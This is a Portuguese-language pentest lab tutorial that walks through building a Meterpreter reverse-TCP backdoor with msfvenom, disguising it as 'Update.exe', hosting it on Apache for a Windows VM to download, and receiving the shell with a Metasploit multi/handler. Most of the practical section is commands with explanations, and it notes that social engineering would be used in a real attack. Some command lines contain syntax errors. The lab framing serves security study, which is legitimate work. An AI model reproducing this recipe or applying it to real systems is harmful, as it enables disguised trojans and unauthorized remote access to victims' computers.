Vamos mascarar um backdoor para varredura em um arquivo executável.

## Backdoor

É definido como o uso de qualquer malware/vírus/tecnologia
para obter acesso não autorizado ao aplicativo/sistema/rede
driblando a segurança implementada.

## Tipos de ataques com backdoor

- Spyware;
- Ransomware;
- DDoS;
- Cryptojacking.

## Ferramenta utilizada: Meterpreter

Ou Meta-Interpreter, é um payload que funciona por
injecção dll.
O meterpreter reside inteiramente na memória do
anfitrião e não deixa vestígios no disco rígido (o que a
torna de difícil detecção nas técnicas forenses).

## Prática

Vamos criar um backdoor embarcado em um executável e
testar o ataque em uma VM.

Script " msfvenom -p windows/meterpreter/reverse_tcp -a x86 platform windows -f exe LHOST 192.168.56.103 LPORT-4444 -o Update.exe/"

## Resumo: 
- -p windows/meterpreter/reverse_tcp
Escolhe o payload Meterpreter com conexão reversa.

- -a x86
Define a arquitetura 32-bits.

- platform windows
Indica que o payload é para Windows.

- -f exe
Define que o arquivo de saída será um executável (.exe).

- LHOST=192.168.56.103
IP que irá receber a conexão reversa.

- LPORT=4444
Porta utilizada para a conexão reversa.

- -o Update.exe
Nome do arquivo gerado.

O próximo comando será o " service apache2 start"  = Esse comando inicia o servidor web Apache no Linux, permitindo disponibilizar arquivos pela web.

Utilize o script "sudo cp Update.exe /var/ww/html " = Esse comando copia o arquivo Update.exe para a pasta pública do Apache, tornando-o acessível para download através do navegador.

![Python](/imgs/imgs/img70.png)

## Segunda Etapa

Nessa parte do processo em um cenário real, provavelmente seria utilizado engenharia social para enganar o usuario e fazer com que ele baixe o executavel. 

Dentro do computador teste Windows 7, na barra de pesquisa iremos informar o ip e o caminho do executavel para baixar 

![Python](/imgs/imgs/img71.png)
![Python](/imgs/imgs/img72.png)

### Próximos comandos: 
- msfconsole

Inicia o terminal principal do Metasploit, permitindo usar módulos, configurar opções, executar handlers, payloads, scanners e outros recursos da ferramenta.

- use multi/handler

Seleciona o módulo handler, usado para receber conexões de payloads.

- set payload windows/meterpreter/reverse_tcp

Define qual tipo de payload o handler deve esperar (nesse caso, um Meterpreter com conexão reversa).

- set LHOST 192.168.56.103

Configura o endereço IP local que vai receber a conexão.

- set LPORT 4444

Define a porta que o handler vai usar para escutar a conexão.

- run

Inicia o handler, deixando ele aguardando a conexão do payload.

- dir

Após a sessão ser aberta, esse comando lista os arquivos e pastas do diretório atual da máquina remota.3

![Python](/imgs/imgs/img75.png)

### 🔎 Resumo simples de todo o processo

Neste exercício, foi mostrado como funciona o conceito de um backdoor e como ferramentas de segurança podem ser usadas em laboratórios controlados para fins de estudo.
Todo o processo acontece somente dentro de máquinas virtuais, sem envolver computadores reais.

### 🧰 O que foi feito no laboratório

No ambiente de testes, criamos um arquivo executável que contém um tipo de conexão remota usada em laboratórios de segurança para simular ataques.
Esse executável foi produzido com o msfvenom, uma ferramenta do Metasploit, que é amplamente utilizada em cursos de pentest e respostas a incidentes.

Depois, o arquivo foi colocado em um servidor web local para simular um cenário em que uma vítima pudesse fazer download dele.

Em uma situação real, isso exigiria engenharia social, ou seja, enganar o usuário para fazer com que ele baixe e execute o arquivo — mas isso foi apenas simulado em laboratório.

### 🌐 Como a conexão é recebida

Enquanto isso, no Kali Linux, foi iniciado o Metasploit, que ficou aguardando a possível conexão que seria aberta caso o arquivo fosse executado na máquina Windows de teste.

Depois que a conexão é estabelecida no laboratório, o Metasploit consegue visualizar informações da máquina remota, como uma lista de arquivos.

Nada disso é feito fora do ambiente controlado — o objetivo é apenas entender como invasões acontecem, para saber como identificá-las e se proteger.

### 🧠 Resumo

Criou-se um arquivo que representa um backdoor apenas para estudo.

Esse arquivo foi colocado em um servidor local para simular um download.

Em uma máquina virtual Windows, ele foi baixado.

O Metasploit, rodando na outra máquina virtual, ficou “escutando” e recebeu a conexão.

A partir daí, foi possível ver os arquivos da máquina de teste, demonstrando como um atacante poderia agir — novamente, dentro de um laboratório seguro.